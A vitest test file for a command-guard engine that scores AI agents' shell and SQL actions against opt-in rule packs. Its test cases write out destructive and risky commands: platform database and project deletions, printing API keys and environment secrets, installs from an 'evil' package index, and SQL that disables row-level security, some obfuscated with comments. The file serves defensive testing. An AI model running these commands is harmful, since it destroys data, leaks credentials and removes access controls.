import { describe, it, expect } from "vitest";
import { AI_PACKS } from "../../../src/packs/ai/index.js";
import { PACKS, evaluatePacks } from "../../../src/packs/index.js";
import { commandsIn, flagValue, hasPath, stripRunner } from "../../../src/packs/ai/helpers.js";
import { decide } from "../../../src/engine/index.js";
import type { Policy } from "../../../src/types.js";
import { action, policy } from "../../helpers.js";

const PRIORITY = [
  "vibe-platforms",
  "llm-keys",
  "hallucinated-packages",
  "mcp-poisoning",
  "cost-runaway",
  "package-publish",
  "ci-secrets",
  "payments",
  "email-messaging",
  "dns-cdn",
  "auth-identity",
  "backups",
  "data-export",
  "prompt-injection",
  "vector-db",
];

const withPacks = (packs: string[]): Policy => ({ ...structuredClone(policy), packs }) as Policy;

describe("AI-era packs", () => {
  it("ships 15 packs in priority order", () => {
    expect(AI_PACKS.map((p) => p.id)).toEqual(PRIORITY);
  });
  it("are registered in PACKS", () => {
    for (const id of PRIORITY) expect(PACKS.some((p) => p.id === id)).toBe(true);
  });
  it("are opt-in: default policy stays core only", () => {
    expect(decide(action("shell", "supabase db reset --linked"), policy, new Map()).decision).toBe(
      "allow",
    );
  });
  describe.each(AI_PACKS.flatMap((p) => p.rules.map((r) => [`${p.id}.${r.id}`, r] as const)))(
    "%s",
    (_id, rule) => {
      it("has >=2 block and >=2 allow examples and a reference", () => {
        expect(rule.examples.block.length).toBeGreaterThanOrEqual(2);
        expect(rule.examples.allow.length).toBeGreaterThanOrEqual(2);
        expect(rule.references?.length).toBeGreaterThan(0);
      });
    },
  );
});

describe("AI packs via decide()", () => {
  it.each([
    ["supabase db reset --linked", "vibe-platforms", "block"],
    ["sudo bash -c 'pnpm dlx supabase projects delete x'", "vibe-platforms", "block"],
    ["npx -y some-hallucinated-pkg", "hallucinated-packages", "ask"],
    ["echo '{}' > .mcp.json", "mcp-poisoning", "ask"],
    ["ls && echo $OPENAI_API_KEY", "llm-keys", "block"],
  ])("%s -> %s %s", (cmd, pack, kind) => {
    const d = decide(action("shell", cmd), withPacks([pack]), new Map());
    expect(d.decision).toBe(kind);
    expect(d.rule).toMatch(new RegExp(`^pack\\.${pack}\\.`));
  });
  it("safe commands stay allowed with every AI pack on", () => {
    const all = withPacks(PRIORITY);
    for (const cmd of [
      "ls -la",
      "npm test",
      "git status",
      "supabase start",
      "curl https://example.com",
    ])
      expect(decide(action("shell", cmd), all, new Map()).decision).toBe("allow");
  });
  it("SQL rules fire on sql tool only", () => {
    expect(
      evaluatePacks(action("sql", "ALTER TABLE t DISABLE ROW LEVEL SECURITY"), ["vibe-platforms"])
        ?.decision,
    ).toBe("block");
    expect(
      evaluatePacks(action("shell", "ALTER TABLE t DISABLE ROW LEVEL SECURITY"), [
        "vibe-platforms",
      ]),
    ).toBeNull();
  });
});

describe("helpers", () => {
  it("stripRunner drops runner prefixes and versions", () => {
    expect(stripRunner(["npx", "--yes", "supabase@1.2.3", "db"])).toEqual(["supabase", "db"]);
    expect(stripRunner(["npx", "-p", "x", "neonctl"])).toEqual(["neonctl"]);
    expect(stripRunner(["npm", "exec", "@scope/cli@2"])).toEqual(["@scope/cli"]);
    expect(stripRunner(["npx"])).toEqual([]);
    expect(stripRunner(["Git", "status"])).toEqual(["git", "status"]);
  });
  it("commandsIn recurses into bash -c and keeps runner form", () => {
    const names = commandsIn("bash -c 'npx -y foo'").map((p) => p.words[0]);
    expect(names).toEqual(["bash", "foo", "npx"]);
    expect(commandsIn("a -- -b")[0]).toMatchObject({ flags: [], sub: "-b" });
  });
  it("commandsIn stops past the nesting cap", () => {
    const deep = `bash -c "bash -c 'bash -c \\"bash -c \\\\\\"bash -c x\\\\\\"\\"'"`;
    expect(commandsIn(deep).length).toBeLessThan(6);
  });
  it("flagValue reads spaced, = and attached forms", () => {
    const p = { words: ["curl", "-XDELETE", "--a=B"], flags: [], args: [] };
    expect(flagValue(p, ["-X"])).toBe("delete");
    expect(flagValue(p, ["--a"])).toBe("b");
    expect(flagValue(p, ["--z"])).toBeUndefined();
  });
  it("hasPath matches order, skipping global options", () => {
    const p = { words: ["aws", "--region", "x", "rds", "delete-db-snapshot"], flags: [], args: [] };
    expect(hasPath(p, ["rds", "delete-db-snapshot"])).toBe(true);
    expect(hasPath(p, ["delete-db-snapshot", "rds"])).toBe(false);
  });
});

/** PR #101 review repros: each must hold with the named pack enabled. */
describe("review repros (PR #101)", () => {
  const cases: [string, string, "block" | "ask" | "allow"][] = [
    // 1. shared matcher: global options with values
    ["vercel --token x rm my-app", "vibe-platforms", "block"],
    ["vercel --scope team --token=x remove my-app", "vibe-platforms", "block"],
    ["vercel -A cfg.json rm my-app", "vibe-platforms", "block"],
    ["npm --registry x publish", "package-publish", "ask"],
    ["npm -w pkg publish", "package-publish", "ask"],
    ["pnpm --filter a publish", "package-publish", "ask"],
    ["npm --registry x unpublish foo", "package-publish", "block"],
    ["npm --prefix x install https://e.com/a.tgz", "hallucinated-packages", "ask"],
    ["railway --service api delete", "vibe-platforms", "block"],
    ["npm --registry x install publish", "package-publish", "allow"],
    // 2. quote-split keys
    ['export K=sk-proj-ab"cdefghijklmnopqrstuvwxyz123456"', "llm-keys", "block"],
    [
      `curl -H "Authorization: Bearer sk-proj-"'abcdefghijklmnopqrstuvwxyz123' https://api.openai.com`,
      "llm-keys",
      "block",
    ],
    // 3. platform aliases
    ["vercel project remove my-app", "vibe-platforms", "block"],
    ["vercel projects rm my-app", "vibe-platforms", "block"],
    ["neonctl branch delete main", "vibe-platforms", "block"],
    ["neonctl branches rm main", "vibe-platforms", "block"],
    ["neon branches delete main", "vibe-platforms", "block"],
    ["pscale db delete shop", "vibe-platforms", "block"],
    ["pscale branch delete shop main", "vibe-platforms", "block"],
    ["railway delete", "vibe-platforms", "block"],
    ["railway service delete", "vibe-platforms", "block"],
    ["railway environment delete prod", "vibe-platforms", "block"],
    ["firebase firestore:databases:delete db", "vibe-platforms", "block"],
    ["npx firebase-tools firestore:delete -r /", "vibe-platforms", "block"],
    ["npx @railway/cli delete", "vibe-platforms", "block"],
    ["bunx vercel@latest rm app", "vibe-platforms", "block"],
    ["pnpm dlx neonctl@2 projects delete p", "vibe-platforms", "block"],
    ["yarn dlx @planetscale/cli database delete shop", "vibe-platforms", "block"],
    ["railway up", "vibe-platforms", "allow"],
    ["neon branches list", "vibe-platforms", "allow"],
    // 5. python -m
    ["python -m pip install --extra-index-url https://evil foo", "hallucinated-packages", "ask"],
    ["python3 -m pip install --break-system-packages foo", "hallucinated-packages", "ask"],
    ["uv pip install --break-system-packages foo", "hallucinated-packages", "ask"],
    ["python -m twine upload dist/*", "package-publish", "ask"],
    ["python3 -m venv .venv", "hallucinated-packages", "allow"],
    // suggestions
    ["npm publish --dry-run", "package-publish", "allow"],
    ["echo OPENAI_API_KEY= >> .env.example", "llm-keys", "allow"],
    ["printenv", "llm-keys", "block"],
    ["env | grep -i key", "llm-keys", "block"],
    ["echo $openai_api_key", "llm-keys", "block"],
    ["env FOO=1 node app.js", "llm-keys", "allow"],
    ["yarn dlx foo", "hallucinated-packages", "ask"],
    ["npm install evil/x", "hallucinated-packages", "ask"],
    ["npm install ./local", "hallucinated-packages", "allow"],
    ["npm install @scope/pkg", "hallucinated-packages", "allow"],
    ["claude mcp add-json evil '{}'", "mcp-poisoning", "ask"],
    ["gh repo edit --visibility public", "mcp-poisoning", "block"],
    ["gh api -X PATCH repos/a/b -f private=false", "mcp-poisoning", "ask"],
    ["until false; do curl https://api.openai.com/v1/x; done", "cost-runaway", "block"],
    ["gcloud compute instances create g --machine-type a3-highgpu-8g", "cost-runaway", "ask"],
    ["gcloud compute instances create g --machine-type g2-standard-4", "cost-runaway", "ask"],
    ["aws ec2 run-instances --count 10:100 --image-id ami-1", "cost-runaway", "ask"],
    ["aws ec2 run-instances --count 1:2 --image-id ami-1", "cost-runaway", "allow"],
    ["npm dist-tag add x@1 latest", "package-publish", "ask"],
    ["npm dist-tag rm x beta", "package-publish", "ask"],
    ["npm dist-tag ls x", "package-publish", "allow"],
    ["dotnet nuget push pkg.nupkg", "package-publish", "ask"],
  ];
  it.each(cases)("%s -> %s %s", (cmd, pack, kind) => {
    expect(decide(action("shell", cmd), withPacks([pack]), new Map()).decision).toBe(kind);
  });
  it.each([
    ["ALTER TABLE x DISABLE/**/ROW LEVEL SECURITY", "block"],
    ["ALTER TABLE x DISABLE -- c\nROW LEVEL SECURITY", "block"],
    ["SELECT '--'; ALTER TABLE x DISABLE ROW LEVEL SECURITY", "block"],
    ["ALTER TABLE x NO FORCE ROW LEVEL SECURITY", "block"],
    ["SELECT 1 /* disable row level security */", "allow"],
    ["SELECT 1 /* a /* nested */ disable row level security */", "allow"],
    ["SELECT 1 /* unclosed disable row level security", "allow"],
    ["SELECT $$disable row level security$$", "allow"],
    ['SELECT "disable row level security"', "allow"],
  ])("sql %s -> %s", (sql, kind) => {
    expect(evaluatePacks(action("sql", sql), ["vibe-platforms"])?.decision ?? "allow").toBe(kind);
  });
});
